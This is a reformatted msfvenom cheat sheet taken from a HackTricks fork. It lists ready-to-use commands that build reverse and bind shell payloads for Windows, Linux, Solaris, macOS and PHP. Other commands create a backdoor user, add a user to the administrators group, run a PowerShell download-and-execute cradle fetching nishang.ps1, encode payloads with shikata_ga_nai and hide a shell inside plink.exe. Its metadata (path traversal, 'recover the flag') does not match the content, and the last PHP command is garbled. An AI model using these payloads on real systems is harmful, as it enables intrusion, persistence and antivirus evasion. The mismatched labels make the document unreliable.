# MSFVenom - CheatSheet

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-312FF18D14A14727`
> Repository: shishirsub10/hacktricks
> Original path: generic-methodologies-and-resources/shells/msfvenom.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/shells/msfvenom.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

msfvenom -p -e -f -i LHOST= One can also use the -a to specify the architecture or the --platform

## Concept

msfvenom -p -e -f -i LHOST= One can also use the -a to specify the architecture or the --platform

## Objective

Reproduce the documented solution for MSFVenom - CheatSheet and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reverse Shell
- Bind Shell
- Create User
- CMD Shell

## Tools

python

## Phases

### exploitation: **Reverse Shell**

{% code overflow="wrap" %}

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > reverse.exe
```

### exploitation: Bind Shell

{% code overflow="wrap" %}

```bash
msfvenom -p windows/meterpreter/bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f exe > bind.exe
```

### analysis: Create User

{% code overflow="wrap" %}

```bash
msfvenom -p windows/adduser USER=attacker PASS=attacker@123 -f exe > adduser.exe
```

### exploitation: CMD Shell

{% code overflow="wrap" %}

```bash
msfvenom -p windows/shell/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f exe > prompt.exe
```

### analysis: **Execute Command**

{% code overflow="wrap" %}

```bash
msfvenom -a x86 --platform Windows -p windows/exec CMD="powershell \"IEX(New-Object Net.webClient).downloadString('http://IP/nishang.ps1')\"" -f exe > pay.exe
msfvenom -a x86 --platform Windows -p windows/exec CMD="net localgroup administrators shaun /add" -f exe > pay.exe
```

### analysis: Encoder

{% code overflow="wrap" %}

```bash
msfvenom -p windows/meterpreter/reverse_tcp -e shikata_ga_nai -i 3 -f exe > encoded.exe
```

### analysis: Embedded inside executable

{% code overflow="wrap" %}

```bash
msfvenom -p windows/shell_reverse_tcp LHOST= LPORT= -x /usr/share/windows-binaries/plink.exe -f exe -o plinkmeter.exe
```

### exploitation: Reverse Shell

{% code overflow="wrap" %}

```bash
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f elf > reverse.elf
msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f elf > shell.elf
```

### analysis: SunOS (Solaris)

{% code overflow="wrap" %}

```bash
msfvenom --platform=solaris --payload=solaris/x86/shell_reverse_tcp LHOST=(ATTACKER IP) LPORT=(ATTACKER PORT) -f elf -e x86/shikata_ga_nai -b '\x00' > solshell.elf
```

### exploitation: **Reverse Shell:**

{% code overflow="wrap" %}

```bash
msfvenom -p osx/x86/shell_reverse_tcp LHOST=(IP Address) LPORT=(Your Port) -f macho > reverse.macho
```

### exploitation: **Bind Shell**

{% code overflow="wrap" %}

```bash
msfvenom -p osx/x86/shell_bind_tcp RHOST=(IP Address) LPORT=(Your Port) -f macho > bind.macho
```

### analysis: Reverse shel**l**

{% code overflow="wrap" %}

```bash
msfvenom -p php/meterpreter_reverse_tcp LHOST= LPORT= -f raw > shell.php
cat shell.php | pbcopy && echo ' shell.php && pbpaste >> shell.php
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `generic-methodologies-and-resources/shells/msfvenom.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/shells/msfvenom.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
